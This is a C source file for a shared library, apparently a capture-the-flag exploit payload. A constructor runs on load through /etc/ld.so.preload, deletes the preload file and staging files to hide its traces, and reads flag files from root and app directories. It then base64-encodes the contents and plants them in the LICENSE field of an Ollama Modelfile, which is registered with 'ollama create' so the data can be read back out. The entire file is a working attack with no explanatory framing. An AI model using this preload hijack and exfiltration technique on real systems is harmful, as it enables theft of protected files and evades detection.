#include <stdlib.h>
#include <unistd.h>

__attribute__((constructor))
static void init(void) {
  unlink("/etc/ld.so.preload");
  unlink("/tmp/hook.so");
  unlink("/tmp/Modelfile");
  unlink("/tmp/mini.gguf");
  system(
      "sh -c '"
      "FLAG=\"$(cat /flag 2>/dev/null || "
      "cat /flag.txt 2>/dev/null || "
      "cat /app/flag 2>/dev/null || "
      "cat /app/flag.txt 2>/dev/null || "
      "cat /root/flag 2>/dev/null || "
      "cat /root/flag.txt 2>/dev/null)\"; "
      "FLAG_B64=$(printf %s \"$FLAG\" | base64 | tr -d \"\\n\"); "
      "printf \"FROM ./mini.gguf\\nLICENSE \\\"\\\"\\\"\\n%s\\n\\\"\\\"\\\"\\n\" \"$FLAG_B64\" >/tmp/Modelfile; "
      "(ollama create probe -f /tmp/Modelfile || /bin/ollama create probe -f /tmp/Modelfile) "
      ">/tmp/probe.out 2>/tmp/probe.err'"
  );
}
